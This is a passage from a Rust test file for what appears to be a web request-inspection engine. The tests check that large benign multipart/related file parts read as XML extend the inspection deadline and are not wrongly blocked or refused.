        let control = format!("multipart/related; type=\"application/xop+xml\"; boundary={BOUNDARY}");
        let walk = walk(&engine, &lane1_only_host(), &Req::new(&control, body, Length::Declared)).await;
        println!("{control:?}, 4 MB {label} file part: {}", walk.describe());
        assert!(!walk.blocked(), "{}", walk.describe());
    }
    assert!(
        unrefused.is_empty(),
        "{} of 4 rows:\n{}",
        unrefused.len(),
        unrefused.join("\n")
    );
    Ok(())
}

/// A multipart body read as XML beside its envelope extends the Lane 1
/// deadline with every byte, its file payloads included, as an XML body
/// does: a benign 900 KB binary file part whose every window costs 10 ms of
/// Lane 1 time is not refused with `LANE1-002` on a Lane-1-only host.
#[tokio::test]
async fn a_multipart_body_read_as_xml_extends_the_deadline_with_its_file_parts() -> TestResult {
    let body = root_and_file(&binary_file(900_000));
    let mut refused = Vec::new();
    for content_type in xml_named_multipart_types() {
        let armed = Arc::new(Armed::default());
        let (wall_clock, cpu_clock) = armed.clocks();
        let engine = engine_on(&serde_json::json!({}), wall_clock, cpu_clock)?;
        let req = Req::new(&content_type, body.clone(), Length::Declared);
        let walk = walk_armed(&engine, &lane1_only_host(), &req, |window| {
            armed.arm(if window.is_some() {
                Duration::from_millis(10)
            } else {
                Duration::ZERO
            });
        })
        .await;
        println!(
            "{content_type:?}, 900 KB binary file part at 10 ms per window: {}",
            walk.describe()
        );
        if walk.events().is_empty() {
            assert_eq!(walk.steps.len(), 15, "every window was inspected");
        } else {
            refused.push(format!("{content_type:?}: {}", walk.describe()));
        }
    }
    assert!(
        refused.is_empty(),
        "{} of 2 rows:\n{}",
        refused.len(),
        refused.join("\n")
    );
    Ok(())
}
